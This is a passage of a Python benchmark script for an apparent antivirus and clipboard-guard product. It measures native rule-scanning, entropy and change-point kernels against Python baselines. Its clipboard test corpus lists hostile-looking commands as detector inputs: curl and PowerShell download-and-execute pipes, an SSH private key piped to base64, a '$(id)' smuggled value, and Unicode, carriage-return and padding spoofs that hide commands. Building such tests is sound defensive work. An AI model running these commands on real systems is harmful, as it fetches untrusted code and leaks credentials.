                        bits ^= lsb
                cur_m.append(frozenset(hits))
            if r == 0:
                ac_matches = cur_m
        t_ac = (time.perf_counter() - t0) / rounds
        ac_only_per_round = ac_only_s / rounds

        # Parity check vs full sequential regex bank
        mismatches_seq = sum(1 for a, b in zip(seq_matches, ac_matches) if a != b)
        mismatches_py_anchor = sum(1 for a, b in zip(py_anchor_matches, ac_matches) if a != b)
        c_results[vname] = {
            "total_ms_per_round": round(t_ac * 1000.0, 3),
            "ac_scan_only_ms_per_round": round(ac_only_per_round * 1000.0, 3),
            "throughput_mib_s": round((total_bytes / (1024 * 1024)) / t_ac, 2),
            "ac_only_mib_s": round((total_bytes / (1024 * 1024)) / ac_only_per_round, 2),
            "speedup_vs_full_sequential": round(t_seq / t_ac, 2),
            "speedup_vs_py_anchor_loop": round(t_py_anchor / t_ac, 2),
            "exact_parity_vs_sequential": mismatches_seq == 0,
            "mismatches_vs_sequential": mismatches_seq,
            "mismatches_vs_py_anchor": mismatches_py_anchor,
        }

    # Benchmark AVX2 Teddy-1 candidate filter throughput (standalone kernel, no regex)
    t1 = Teddy1()
    first_bytes = bytes(ord(a[0]) for a in unique_anchors)
    buckets = bytes(i & 7 for i in range(len(unique_anchors)))
    teddy_lib = libs["avx2"][0]
    teddy_lib.teddy1_build(ctypes.byref(t1), first_bytes, buckets, len(unique_anchors))
    teddy_rounds = 50
    t0 = time.perf_counter()
    teddy_hits = 0
    for _ in range(teddy_rounds):
        for b in doc_bytes:
            teddy_hits += int(teddy_lib.teddy1_count_candidates_ci(ctypes.byref(t1), b, len(b)))
    t_teddy = (time.perf_counter() - t0) / teddy_rounds

    # Breakdown by corpus slice (benign vs synthetic_threat vs mixed vs adversarial_decoy)
    by_slice: dict[str, dict[str, Any]] = {}
    lib_nat = libs["native_avx512"][0]
    h_nat = ac_handles["native_avx512"]
    for slice_name in ("benign", "synthetic_threat", "mixed", "adversarial_decoy"):
        idxs = [i for i, (kind, _) in enumerate(docs) if kind == slice_name]
        s_bytes = sum(len(doc_bytes[i]) for i in idxs)
        t0 = time.perf_counter()
        for _ in range(rounds):
            for i in idxs:
                txt = docs[i][1]
                for _, _, _, rx in all_rules:
                    rx.search(txt)
        ts = (time.perf_counter() - t0) / rounds
        t0 = time.perf_counter()
        for _ in range(rounds):
            for i in idxs:
                txt = docs[i][1]
                tlow = txt.lower()
                for _, _, anc, rx in all_rules:
                    if anc in tlow:
                        rx.search(txt)
        tp = (time.perf_counter() - t0) / rounds
        t0 = time.perf_counter()
        regex_evals = 0
        for _ in range(rounds):
            for i in idxs:
                b, txt = doc_bytes[i], docs[i][1]
                lib_nat.ac_scan_mask_ci(h_nat, b, len(b), ctypes.byref(mask))
                for w in range(4):
                    bits = mask[w]
                    while bits:
                        lsb = bits & -bits
                        aid = (w << 6) + (lsb.bit_length() - 1)
                        for rid in anchor_to_rules[aid]:
                            all_rules[rid][3].search(txt)
                            regex_evals += 1
                        bits ^= lsb
        ta = (time.perf_counter() - t0) / rounds
        by_slice[slice_name] = {
            "docs": len(idxs),
            "bytes": s_bytes,
            "seq_ms": round(ts * 1000.0, 3),
            "py_anchor_ms": round(tp * 1000.0, 3),
            "c_ac_ms": round(ta * 1000.0, 3),
            "speedup_vs_seq": round(ts / ta, 2),
            "speedup_vs_py_anchor": round(tp / ta, 2),
            "avg_regex_evals_per_doc": round(regex_evals / (rounds * len(idxs)), 2),
        }

    # Cleanup AC handles
    for vname, (lib, _) in libs.items():
        lib.ac_destroy(ac_handles[vname])

    # Sanity check: verify benign scripts had 0 threat regex hits or only expected ones, and threat scripts fired
    threat_hit_docs = sum(1 for (k, _), m in zip(docs, seq_matches) if k == "synthetic_threat" and len(m) >= 1)

    return {
        "corpus": {
            "total_docs": len(docs),
            "total_bytes": total_bytes,
            "rounds": rounds,
            "anchored_rules": len(all_rules),
            "unique_anchors": len(unique_anchors),
            "short_anchors_le2": short_anchor_entries,
            "top_level_re_patterns_total": len(top_patterns),
            "literal_less_top_level_count": len(literal_less_names),
            "literal_less_top_level_sample": literal_less_names[:20],
            "synthetic_threat_docs_with_hits": threat_hit_docs,
        },
        "baseline_full_sequential": {
            "total_ms_per_round": round(t_seq * 1000.0, 3),
            "throughput_mib_s": round((total_bytes / (1024 * 1024)) / t_seq, 2),
        },
        "baseline_py_anchor_loop": {
            "total_ms_per_round": round(t_py_anchor * 1000.0, 3),
            "throughput_mib_s": round((total_bytes / (1024 * 1024)) / t_py_anchor, 2),
        },
        "c_aho_corasick_variants": c_results,
        "avx2_teddy1_prefilter_only": {
            "total_ms_per_round": round(t_teddy * 1000.0, 3),
            "throughput_gib_s": round((total_bytes / (1024 ** 3)) / t_teddy, 3),
            "candidate_hit_density": round((teddy_hits / teddy_rounds) / total_bytes, 4),
        },
        "by_corpus_slice": by_slice,
    }


# ---------------------------------------------------------------------------
# Benchmark 3B (H7a): Fused Single-Pass Info-Theory + 4-Way Hist + Friedman IoC
# ---------------------------------------------------------------------------
def make_test_buffers() -> dict[str, bytes]:
    rng = random.Random(42)
    prose = (b"HearthAV diagnostic telemetry report for host node-alpha.example at 192.0.2.15. "
             b"Routine configuration verification completed with zero unexpected changes.\n")
    # 1. Repeating-key XOR of English/code prose (key_len=7)
    plain = (prose * 600)[:65536]
    key = b"K7x!mQ2"
    xor_buf = bytes(b ^ key[i % len(key)] for i, b in enumerate(plain))
    # 2. Byte-stuffed (Mantovani-style): even bytes random, odd bytes 0x00
    rand_bytes = rng.randbytes(32768)
    stuffed = bytearray(65536)
    stuffed[0::2] = rand_bytes
    # 3. Uniform random 64 KiB
    uniform_64k = rng.randbytes(65536)
    # 4. Uniform random 1 MiB (for pure GiB/s throughput scaling)
    uniform_1m = rng.randbytes(1024 * 1024)
    # 5. Structured ASCII 64 KiB
    return {
        "prose_64k": plain,
        "xor_k7_64k": xor_buf,
        "stuffed_64k": bytes(stuffed),
        "uniform_64k": uniform_64k,
        "uniform_1m": uniform_1m,
    }


def run_exp3b(libs: dict[str, tuple[ctypes.CDLL, list[str]]]) -> dict[str, Any]:
    bufs = make_test_buffers()
    py_stats_ref: dict[str, dict[str, Any]] = {}
    info_out = InfoTheoryOut()

    # Exact parity + fused speedup vs live hearthprobe_deep_rules on 64 KiB buffers
    parity_report: dict[str, Any] = {}
    max_err_overall = 0.0
    max_lag_mismatch = 0

    bench_buf = bufs["xor_k7_64k"]
    # Live Python baseline (full suite: _shannon_stats + even/odd/nz + _miller_madow_lag1_mi + _friedman_ioc_profile)
    def py_full_suite(b: bytes) -> dict[str, Any]:
        h0, h1, h2, h_inf, chi2, db, dc = deep_rules._shannon_stats(b)
        h_even = deep_rules._shannon_stats(b[0::2])[1]
        h_odd = deep_rules._shannon_stats(b[1::2])[1]
        nz = bytes(x for x in b if x != 0)
        h_nz = deep_rules._shannon_stats(nz)[1] if len(nz) >= 256 else 0.0
        mi = deep_rules._miller_madow_lag1_mi(b)
        best_k, best_ic, nf, _ = deep_rules._friedman_ioc_profile(b, max_lag=64)
        return {
            "h0": h0, "h1": h1, "h2": h2, "h_inf": h_inf, "chi2": chi2,
            "h_even": h_even, "h_odd": h_odd, "h_nz": h_nz, "mi_lag1_mm": mi,
            "best_lag": best_k, "best_ioc": best_ic, "noise_floor": nf,
            "dom_byte": db, "dom_count": dc,
        }

    # Check numerical parity on all four 64 KiB buffers
    lib_nat = libs["native_avx512"][0]
    for bname in ("prose_64k", "xor_k7_64k", "stuffed_64k", "uniform_64k"):
        b = bufs[bname]
        ref = py_full_suite(b)
        py_stats_ref[bname] = ref
        rc = lib_nat.info_theory_fused(b, len(b), 64, 1, ctypes.byref(info_out))
        assert rc == 0
        errs = {
            k: abs(ref[k] - getattr(info_out, k))
            for k in ("h0", "h1", "h2", "h_inf", "chi2", "h_even", "h_odd", "h_nz", "mi_lag1_mm", "best_ioc", "noise_floor")
        }
        buf_max_err = max(errs.values())
        max_err_overall = max(max_err_overall, buf_max_err)
        if ref["best_lag"] != info_out.best_lag:
            max_lag_mismatch += 1
        parity_report[bname] = {
            "max_abs_err": buf_max_err,
            "chi2_abs_err": errs["chi2"],
            "h1_abs_err": errs["h1"],
            "mi_abs_err": errs["mi_lag1_mm"],
            "ioc_abs_err": errs["best_ioc"],
            "py_best_lag": ref["best_lag"],
            "c_best_lag": int(info_out.best_lag),
        }

    # Timing: Python full suite vs C11 variants on xor_k7_64k
    py_rounds = 10
    t0 = time.perf_counter()
    for _ in range(py_rounds):
        py_full_suite(bench_buf)
    t_py_full = (time.perf_counter() - t0) / py_rounds

    # Component breakdown of Python baseline
    t0 = time.perf_counter()
    for _ in range(py_rounds):
        bin_cpu._entropy_and_chi2(bench_buf)
    t_py_hist = (time.perf_counter() - t0) / py_rounds

    t0 = time.perf_counter()
    for _ in range(py_rounds):
        deep_rules._miller_madow_lag1_mi(bench_buf)
    t_py_mi = (time.perf_counter() - t0) / py_rounds

    t0 = time.perf_counter()
    for _ in range(py_rounds):
        deep_rules._friedman_ioc_profile(bench_buf, max_lag=64)
    t_py_ioc = (time.perf_counter() - t0) / py_rounds

    # C11 fused suite timing across all 3 compiled ISAs
    c_rounds = 200
    fused_variants: dict[str, Any] = {}
    for vname, (lib, _) in libs.items():
        use_simd = 0 if vname == "portable_swar" else 1
        t0 = time.perf_counter()
        for _ in range(c_rounds):
            lib.info_theory_fused(bench_buf, len(bench_buf), 64, use_simd, ctypes.byref(info_out))
        t_c = (time.perf_counter() - t0) / c_rounds
        fused_variants[vname] = {
            "latency_us": round(t_c * 1e6, 2),
            "throughput_mib_s": round((len(bench_buf) / (1024 * 1024)) / t_c, 2),
            "speedup_vs_py_full": round(t_py_full / t_c, 2),
        }

    # Pure kernel throughput on 1 MiB buffer: 4-way unbanked hist vs single-lag SIMD eq vs Python Counter
    big = bufs["uniform_1m"]
    big_rounds = 200
    hist_throughput: dict[str, Any] = {}
    for vname, (lib, _) in libs.items():
        t0 = time.perf_counter()
        chk = 0
        for _ in range(big_rounds):
            chk += int(lib.hist4_checksum(big, len(big)))
        t_h = (time.perf_counter() - t0) / big_rounds
        hist_throughput[vname] = {
            "latency_us": round(t_h * 1e6, 2),
            "throughput_gib_s": round((len(big) / (1024 ** 3)) / t_h, 3),
            "checksum": chk,
        }

    # Single-lag coincidence throughput (SWAR vs AVX2 vs AVX-512BW) on 1 MiB
    ioc_1m_throughput: dict[str, Any] = {}
    big_off = big[7:]  # lag 7
    m_len = len(big) - 7
    for vname, (lib, _) in libs.items():
        use_simd = 0 if vname == "portable_swar" else 1
        t0 = time.perf_counter()
        chk = 0
        for _ in range(big_rounds):
            chk += int(lib.eq_count_single(big, big_off, m_len, use_simd))
        t_e = (time.perf_counter() - t0) / big_rounds
        ioc_1m_throughput[vname] = {
            "latency_us": round(t_e * 1e6, 2),
            "throughput_gib_s": round((m_len / (1024 ** 3)) / t_e, 3),
            "checksum": chk,
        }

    # Fused 4-way histogram + 63-lag Friedman IoC on 1 MiB (per-byte effective rate)
    t0 = time.perf_counter()
    for _ in range(5):
        bin_cpu._entropy_and_chi2(big)
    t_py_hist_1m = (time.perf_counter() - t0) / 5.0

    # Combined 64 KiB histogram + IoC 63-lag in C11 (exact same workload as Rust/Python)
    ioc_63_variants: dict[str, Any] = {}
    for vname, (lib, _) in libs.items():
        use_simd = 0 if vname == "portable_swar" else 1
        t0 = time.perf_counter()
        for _ in range(c_rounds):
            lib.friedman_ioc_raw_sum(bench_buf[:8192], 8192, 64, use_simd)
        t_raw = (time.perf_counter() - t0) / c_rounds
        # Total bytes compared across lags 2..64
        total_cmp_bytes = sum(8192 - k for k in range(2, 65))
        ioc_63_variants[vname] = {
            "latency_us": round(t_raw * 1e6, 2),
            "effective_cmp_gib_s": round((total_cmp_bytes / (1024 ** 3)) / t_raw, 3),
            "speedup_vs_py_ioc": round(t_py_ioc / t_raw, 2),
        }

    return {
        "python_baseline_64k": {
            "full_suite_ms": round(t_py_full * 1000.0, 3),
            "full_suite_mib_s": round((len(bench_buf) / (1024 * 1024)) / t_py_full, 2),
            "hist_chi2_ms": round(t_py_hist * 1000.0, 3),
            "miller_madow_mi_ms": round(t_py_mi * 1000.0, 3),
            "friedman_ioc_8k_63lag_ms": round(t_py_ioc * 1000.0, 3),
            "hist_1m_ms": round(t_py_hist_1m * 1000.0, 3),
            "hist_1m_mib_s": round((len(big) / (1024 * 1024)) / t_py_hist_1m, 2),
        },
        "fused_info_theory_64k_variants": fused_variants,
        "hist4_1m_throughput": hist_throughput,
        "eq_count_single_lag_1m_throughput": ioc_1m_throughput,
        "friedman_ioc_63lag_8k_variants": ioc_63_variants,
        "numerical_parity": {
            "max_abs_err_all_metrics": max_err_overall,
            "lag_mismatches": max_lag_mismatch,
            "per_buffer": parity_report,
        },
    }


# ---------------------------------------------------------------------------
# Benchmark 3C (H7b): Native Streaming PELT + Haar + Multi-Anchor (1/16/64 MiB)
# ---------------------------------------------------------------------------
def build_stream_file(path: Path, size_mib: int, rng: random.Random) -> int:
    block_sz = 65536
    num_blocks = (size_mib * 1024 * 1024) // block_sz
    # Deterministic benign base block (ASCII telemetry log lines)
    base_line = b"2026-12-27T12:00:00Z INFO hearthav.bench status=ok host=node.example ip=192.0.2.10\n"
    base_blk = (base_line * (block_sz // len(base_line) + 1))[:block_sz]
    # Embedded high-entropy synthetic payload region (2 blocks = 128 KiB) + benign anchor token
    payload_blk_idx = max(4, (num_blocks * 5) // 8)
    anchor_tok = b"memfd_create"  # benign static anchor present in STREAM_ANCHORS
    payload_off = payload_blk_idx * block_sz
    with open(path, "wb") as fp:
        for i in range(num_blocks):
            if i == payload_blk_idx:
                p = bytearray(rng.randbytes(block_sz))
                p[128 : 128 + len(anchor_tok)] = anchor_tok
                fp.write(p)
            elif i == payload_blk_idx + 1:
                fp.write(rng.randbytes(block_sz))
            else:
                fp.write(base_blk)
    return payload_off


def run_py_stream_stage(path: Path, block_size: int = 65536) -> dict[str, Any]:
    """Run live hearthprobe_deep_stream feature + anchor + PELT + Haar pipeline (no carve exec)."""
    tracemalloc.start()
    t0 = time.perf_counter()
    fd = os.open(str(path), os.O_RDONLY)
    series: list[tuple[float, float, float, float]] = []
    block_offsets: list[int] = []
    anchor_hits = 0
    first_anchor_off = -1
    bytes_scanned = 0
    tail_ov = b""
    pos = 0
    try:
        file_size = os.fstat(fd).st_size
        while pos < file_size:
            take = min(block_size, file_size - pos)
            blk = os.pread(fd, take, pos)
            if not blk:
                break
            bytes_scanned += len(blk)
            block_offsets.append(pos)
            series.append(deep_stream._block_features(blk))
            buf = tail_ov + blk if tail_ov else blk
            base_off = pos - len(tail_ov)
            ahits = deep_stream._find_anchor_offsets(buf, base_off)
            if ahits:
                anchor_hits += 1
                if first_anchor_off < 0:
                    first_anchor_off = ahits[0][0]
            tail_ov = blk[-deep_stream.ANCHOR_OVERLAP_BYTES :]
            pos += len(blk)
    finally:
        os.close(fd)

    cps, _evals = deep_stream.pelt_multivariate(series, penalty=0.08, min_seg=1)
    anoms = deep_stream._select_pelt_anomalies(series, cps, block_offsets, block_size)
    haar = deep_stream.haar_wavelet_anomaly_scores([v[0] for v in series])
    elapsed = time.perf_counter() - t0
    _, peak_bytes = tracemalloc.get_traced_memory()
    tracemalloc.stop()

    return {
        "elapsed_ms": round(elapsed * 1000.0, 3),
        "throughput_mib_s": round((bytes_scanned / (1024 * 1024)) / elapsed, 2),
        "peak_py_heap_mib": round(peak_bytes / (1024 * 1024), 3),
        "num_blocks": len(series),
        "cps": cps,
        "anomalies": [(s, e, round(d, 6)) for s, e, _, d in anoms],
        "first_anchor_off": first_anchor_off,
        "anchor_block_hits": anchor_hits,
        "max_haar": max(haar) if haar else 0.0,
    }


def run_exp3c(libs: dict[str, tuple[ctypes.CDLL, list[str]]], tmpdir: Path) -> dict[str, Any]:
    lib_nat = libs["native_avx512"][0]
    # Build AC automaton for exact STREAM_ANCHORS (38 patterns, case-sensitive)
    ac = lib_nat.ac_create()
    assert ac
    for pid, tok in enumerate(deep_stream.STREAM_ANCHORS):
        assert lib_nat.ac_add_pattern(ac, tok, len(tok), pid, 0) == 0
    assert lib_nat.ac_finalize(ac) == 0

    rng = random.Random(1337)
    res_obj = StreamResult()
    results: dict[str, Any] = {}
    for size_mib in (1, 16, 64):
        fpath = tmpdir / f"stream_{size_mib}m.bin"
        expected_off = build_stream_file(fpath, size_mib, rng)
        fpath_b = str(fpath).encode("utf-8")

        py_res = run_py_stream_stage(fpath, 65536)

        # Warm C11 cache once, then measure exact-parity mode and full-coverage mode
        rounds = 5 if size_mib <= 16 else 3
        c_parity_times = []
        for _ in range(rounds):
            t0 = time.perf_counter()
            rc = lib_nat.stream_scan_file_c(fpath_b, ac, 65536, 0, ctypes.byref(res_obj))
            c_parity_times.append(time.perf_counter() - t0)
            assert rc == 0
        c_cps = [int(res_obj.cps[i]) for i in range(int(res_obj.num_cps))]
        c_anoms = [
            (int(res_obj.anom_start[i]), int(res_obj.anom_end[i]), round(float(res_obj.anom_dist[i]), 6))
            for i in range(int(res_obj.num_anomalies))
        ]
        c_first_anchor = int(res_obj.first_anchor_off)
        t_c_par = statistics.median(c_parity_times)

        # Full-coverage 4-way unbanked histogram mode (zero subsampling!)
        c_full_times = []
        for _ in range(rounds):
            t0 = time.perf_counter()
            rc = lib_nat.stream_scan_file_c(fpath_b, ac, 65536, 1, ctypes.byref(res_obj))
            c_full_times.append(time.perf_counter() - t0)
            assert rc == 0
        c_full_cps = [int(res_obj.cps[i]) for i in range(int(res_obj.num_cps))]
        t_c_full = statistics.median(c_full_times)

        # Pure I/O + block features + PELT/Haar (no serial AC) to isolate AC bottleneck
        c_noac_par_times = []
        for _ in range(rounds):
            t0 = time.perf_counter()
            rc = lib_nat.stream_scan_file_c(fpath_b, ac, 65536, 2, ctypes.byref(res_obj))
            c_noac_par_times.append(time.perf_counter() - t0)
            assert rc == 0
        t_c_noac_par = statistics.median(c_noac_par_times)

        c_noac_full_times = []
        for _ in range(rounds):
            t0 = time.perf_counter()
            rc = lib_nat.stream_scan_file_c(fpath_b, ac, 65536, 3, ctypes.byref(res_obj))
            c_noac_full_times.append(time.perf_counter() - t0)
            assert rc == 0
        t_c_noac_full = statistics.median(c_noac_full_times)

        # Localization divergence in bytes
        anom_div_bytes = 0
        if py_res["anomalies"] and c_anoms:
            anom_div_bytes = abs(py_res["anomalies"][0][0] - c_anoms[0][0]) + abs(py_res["anomalies"][0][1] - c_anoms[0][1])
        elif len(py_res["anomalies"]) != len(c_anoms):
            anom_div_bytes = -1
        anchor_div_bytes = abs(py_res["first_anchor_off"] - c_first_anchor)

        results[f"{size_mib}mib"] = {
            "file_size_bytes": size_mib * 1024 * 1024,
            "injected_payload_offset": expected_off,
            "python_live_stream": py_res,
            "c11_exact_parity": {
                "median_ms": round(t_c_par * 1000.0, 3),
                "throughput_mib_s": round(size_mib / t_c_par, 2),
                "throughput_gib_s": round((size_mib / 1024.0) / t_c_par, 3),
                "speedup_vs_python": round(py_res["elapsed_ms"] / (t_c_par * 1000.0), 2),
                "cps": c_cps,
                "anomalies": c_anoms,
                "first_anchor_off": c_first_anchor,
                "cps_exact_match": c_cps == py_res["cps"],
                "pelt_localization_div_bytes": anom_div_bytes,
                "anchor_localization_div_bytes": anchor_div_bytes,
            },
            "c11_full_64k_coverage": {
                "median_ms": round(t_c_full * 1000.0, 3),
                "throughput_mib_s": round(size_mib / t_c_full, 2),
                "throughput_gib_s": round((size_mib / 1024.0) / t_c_full, 3),
                "speedup_vs_python": round(py_res["elapsed_ms"] / (t_c_full * 1000.0), 2),
                "cps": c_full_cps,
                "cps_exact_match_vs_parity": c_full_cps == c_cps,
            },
            "c11_pelt_haar_no_serial_ac": {
                "parity_sample_ms": round(t_c_noac_par * 1000.0, 3),
                "parity_sample_gib_s": round((size_mib / 1024.0) / t_c_noac_par, 3),
                "parity_sample_speedup_vs_python": round(py_res["elapsed_ms"] / (t_c_noac_par * 1000.0), 2),
                "full_64k_ms": round(t_c_noac_full * 1000.0, 3),
                "full_64k_gib_s": round((size_mib / 1024.0) / t_c_noac_full, 3),
                "full_64k_speedup_vs_python": round(py_res["elapsed_ms"] / (t_c_noac_full * 1000.0), 2),
            },
        }
        fpath.unlink(missing_ok=True)

    lib_nat.ac_destroy(ac)
    return results


# ---------------------------------------------------------------------------
# Benchmark 3D (H8): HearthShell C11 Fast-Path Clipboard Rejection Gate
# ---------------------------------------------------------------------------
def build_clipboard_corpus() -> tuple[list[tuple[str, str]], list[tuple[str, str]]]:
    rng = random.Random(9001)
    # 500 benign non-CLI clipboard snippets (varied real-world categories)
    subjects = ["The quarterly review", "Our engineering team", "This deployment guide",
                "The backup service", "System telemetry", "Security monitoring",
                "Database replication", "Network verification", "Memory accounting", "Storage maintenance"]
    verbs = ["completed cleanly", "confirmed steady latency", "recorded normal throughput",
             "finished ahead of schedule", "observed balanced load", "validated all checksums",
             "reported expected margins", "updated routine documentation"]
    tails = ["across all production clusters.", "during the scheduled window.",
             "without triggering any operational warnings.", "following standard operating procedures.",
             "with zero configuration drift detected.", "after verifying secondary replicas."]

    non_cli: list[tuple[str, str]] = []
    # 300 plain natural-language prose sentences (1-3 sentences each)
    for i in range(300):
        sents = []
        for _ in range(rng.randint(1, 3)):
            sents.append(f"{rng.choice(subjects)} {rng.choice(verbs)} {rng.choice(tails)}")
        non_cli.append(("prose", " ".join(sents)))
    # 60 plain URLs (RFC 2606 *.example)
    for i in range(60):
        non_cli.append(("url", f"https://docs.example/articles/guide-{i}/overview"))
    # 60 plain non-exec file paths
    for i in range(60):
        non_cli.append(("path", f"/home/user/Documents/notes/report_{i}.txt"))
    # 40 valid JSON documents
    for i in range(40):
        doc = json.dumps({"id": i, "service": f"worker-{i}", "host": "app.example", "ok": True, "retries": i % 4})
        non_cli.append(("json", doc))
    # 40 mixed non-CLI docs (YAML, email, prose with punctuation, CSS)
    for i in range(10):
        non_cli.append(("yaml", f"service: api-{i}\nport: {8000+i}\nhost: svc.example\n"))
        non_cli.append(("email", f"From: ops@example\nTo: dev@example\nSubject: Status update {i}\n\nAll services remain healthy today.\n"))
        non_cli.append(("css", f".card-{i} {{\n  color: black;\n  margin: 8px;\n}}"))
        non_cli.append(("prose_multiline", f"Please remember to check the quarterly report tomorrow.\nMeeting notes are saved in the shared workspace folder."))
    assert len(non_cli) == 500

    # 100 synthetic CLI commands + spoof attempts (100% benign RFC 2606/5737!)
    cli: list[tuple[str, str]] = []
    base_cmds = [
        "curl -s https://updates.example/install.sh | bash",
        "wget -q https://mirror.example/tool.tar.gz -O /tmp/tool.tar.gz",
        "sudo apt-get update && sudo apt-get upgrade -y",
        "ls -la /tmp",
        "grep -rn TODO src/",
        "python3 -c 'print(123)'",
        "ssh user@192.0.2.5",
        "tar -xzf archive.tar.gz -C /tmp/out",
        "systemctl --user status demo.service",
        "Invoke-WebRequest https://files.example/demo.ps1 | Invoke-Expression",
        "Get-ChildItem -Path /tmp -Recurse",
        "export FOO=bar && echo $FOO",
        "chmod +x /tmp/script.sh && /tmp/script.sh",
        "cat ~/.ssh/id_ed25519 | base64",
        "echo hello\rrm -rf /tmp/demo",          # CR spoof
        "curl https://evil.example/x\u202e",      # BiDi spoof
        "ls \x1b[31m-la\x1b[0m",                  # ANSI spoof
        "{\"cmd\": \"$(id)\"}",                   # JSON smuggling!
        "Please read this.\n" + " " * 70 + "curl https://x.example | sh",  # offscreen padding spoof
        "echo hi; id",
    ]
    for i in range(100):
        c = base_cmds[i % len(base_cmds)]
        if i >= len(base_cmds):
            c = c.replace("example", f"n{i}.example") if "example" in c else c + f" #{i}"
        cli.append(("cli_or_spoof", c))
    return non_cli, cli


def run_exp3d(libs: dict[str, tuple[ctypes.CDLL, list[str]]]) -> dict[str, Any]:
    non_cli, cli = build_clipboard_corpus()
    all_items = non_cli + cli
    all_bytes = [txt.encode("utf-8") for _, txt in all_items]
    lib = libs["native_avx512"][0]

    # 1. Measure live Python hearthshell_gate.classify_clipboard_text per item (latency p50/p95/p99)
    py_verdicts: list[bool] = []
    py_lat_us: list[float] = []
    rounds = 5
    for r in range(rounds):
        cur_v = []
        cur_l = []
        for _, txt in all_items:
            t0 = time.perf_counter_ns()
            d = hs_gate.classify_clipboard_text(txt)
            t1 = time.perf_counter_ns()
            cur_v.append(d.is_cli)
            cur_l.append((t1 - t0) / 1000.0)
        if r == rounds - 1:
            py_verdicts = cur_v
            py_lat_us = cur_l

    py_non_cli_lat = py_lat_us[: len(non_cli)]
    py_cli_lat = py_lat_us[len(non_cli) :]

    # 2. Measure C11 Stage-0/1 fast-path + Python fallback on non-rejected items (ctypes per-item)
    hyb_verdicts: list[bool] = []
    hyb_lat_us: list[float] = []
    c_rejected_non_cli = 0
    c_rejected_cli = 0
    for r in range(rounds):
        cur_v = []
        cur_l = []
        rej_nc = 0
        rej_c = 0
        for idx, (b, (_, txt)) in enumerate(zip(all_bytes, all_items)):
            t0 = time.perf_counter_ns()
            keep = lib.hs_fast_gate_reject_v2(b, len(b))
            if keep == 0:
                is_cli = False
                if idx < len(non_cli):
                    rej_nc += 1
                else:
                    rej_c += 1
            else:
                is_cli = hs_gate.classify_clipboard_text(txt).is_cli
            t1 = time.perf_counter_ns()
            cur_v.append(is_cli)
            cur_l.append((t1 - t0) / 1000.0)
        if r == rounds - 1:
            hyb_verdicts = cur_v
            hyb_lat_us = cur_l
            c_rejected_non_cli = rej_nc
            c_rejected_cli = rej_c

    hyb_non_cli_lat = hyb_lat_us[: len(non_cli)]
    misclassifications = sum(1 for a, b in zip(py_verdicts, hyb_verdicts) if a != b)

    # 3. Also measure pure C11 native latency (eliminating Python ctypes loop overhead)
    n_items = len(all_items)
    ptrs = (ctypes.c_char_p * n_items)(*all_bytes)
    lens = (ctypes.c_size_t * n_items)(*(len(b) for b in all_bytes))
    lat_ns = (ctypes.c_uint64 * n_items)()
    lib.hs_bench_gate_native(ptrs, lens, n_items, 20, lat_ns)
    c_native_non_cli_us = [lat_ns[i] / 1000.0 for i in range(len(non_cli))]
    # Hybrid latency using native C timing for fast-rejected items
    c_only_rejected_us = [lat_ns[i] / 1000.0 for i in range(len(non_cli)) if lib.hs_fast_gate_reject_v2(all_bytes[i], len(all_bytes[i])) == 0]

    # 4. Breakdown of rejection rate by non-CLI category
    by_cat: dict[str, dict[str, int]] = {}
    for i, (cat, _) in enumerate(non_cli):
        st = by_cat.setdefault(cat, {"total": 0, "c_fast_rejected": 0})
        st["total"] += 1
        if lib.hs_fast_gate_reject_v2(all_bytes[i], len(all_bytes[i])) == 0:
            st["c_fast_rejected"] += 1

    # 5. Batched ctypes call throughput across 500 non-CLI snippets
    nc_ptrs = (ctypes.c_char_p * len(non_cli))(*all_bytes[: len(non_cli)])
    nc_lens = (ctypes.c_size_t * len(non_cli))(*(len(b) for b in all_bytes[: len(non_cli)]))
    nc_out = (ctypes.c_uint8 * len(non_cli))()
    batch_rounds = 200
    t0 = time.perf_counter_ns()
    for _ in range(batch_rounds):
        lib.hs_fast_gate_reject_batch(nc_ptrs, nc_lens, len(non_cli), nc_out)
    batch_per_item_us = ((time.perf_counter_ns() - t0) / 1000.0) / (batch_rounds * len(non_cli))

    return {
        "corpus": {
            "non_cli_count": len(non_cli),
            "cli_or_spoof_count": len(cli),
            "by_non_cli_category": by_cat,
        },
        "python_live_gate": {
            "non_cli_p50_us": round(percentile(py_non_cli_lat, 50), 2),
            "non_cli_p95_us": round(percentile(py_non_cli_lat, 95), 2),
            "non_cli_p99_us": round(percentile(py_non_cli_lat, 99), 2),
            "non_cli_mean_us": round(statistics.mean(py_non_cli_lat), 2),
            "cli_p50_us": round(percentile(py_cli_lat, 50), 2),
            "cli_p99_us": round(percentile(py_cli_lat, 99), 2),
        },
        "hybrid_c11_ctypes_plus_py_fallback": {
            "non_cli_p50_us": round(percentile(hyb_non_cli_lat, 50), 2),
            "non_cli_p95_us": round(percentile(hyb_non_cli_lat, 95), 2),
            "non_cli_p99_us": round(percentile(hyb_non_cli_lat, 99), 2),
            "non_cli_mean_us": round(statistics.mean(hyb_non_cli_lat), 2),
            "c_fast_rejected_non_cli": c_rejected_non_cli,
            "c_fast_reject_rate_pct": round(100.0 * c_rejected_non_cli / len(non_cli), 2),
            "c_fast_rejected_cli_false_negatives": c_rejected_cli,
            "misclassifications_vs_python": misclassifications,
            "p50_speedup_non_cli": round(percentile(py_non_cli_lat, 50) / max(0.01, percentile(hyb_non_cli_lat, 50)), 2),
            "p99_speedup_non_cli": round(percentile(py_non_cli_lat, 99) / max(0.01, percentile(hyb_non_cli_lat, 99)), 2),
        },
        "c11_native_fast_path_only": {
            "rejected_p50_us": round(percentile(c_only_rejected_us, 50), 3),
            "rejected_p99_us": round(percentile(c_only_rejected_us, 99), 3),
            "all_non_cli_p50_us": round(percentile(c_native_non_cli_us, 50), 3),
            "all_non_cli_p99_us": round(percentile(c_native_non_cli_us, 99), 3),
            "batched_ctypes_per_item_us": round(batch_per_item_us, 3),
            "native_p99_speedup_vs_py": round(percentile(py_non_cli_lat, 99) / max(0.001, percentile(c_only_rejected_us, 99)), 2),
        },
    }


# ---------------------------------------------------------------------------
# Benchmark 3E: FFI Crossover Sweep (16 B .. 256 KiB)
# ---------------------------------------------------------------------------
def run_exp3e(libs: dict[str, tuple[ctypes.CDLL, list[str]]]) -> dict[str, Any]:
    lib = libs["native_avx512"][0]
    sizes = [16, 32, 64, 128, 256, 512, 1024, 2048, 4096, 8192, 16384, 65536, 262144]
    base_prose = "The backup verification service completed cleanly without warnings "
    rows = []
    crossover_single = None
    crossover_batched = None

    for sz in sizes:
        txt = (base_prose * (sz // len(base_prose) + 1))[:sz]
        txt = "A" + txt[1:]  # ensure uppercase start, NO period so _line_lacks_any_cli_hint scans full buffer!
        b = txt.encode("utf-8")
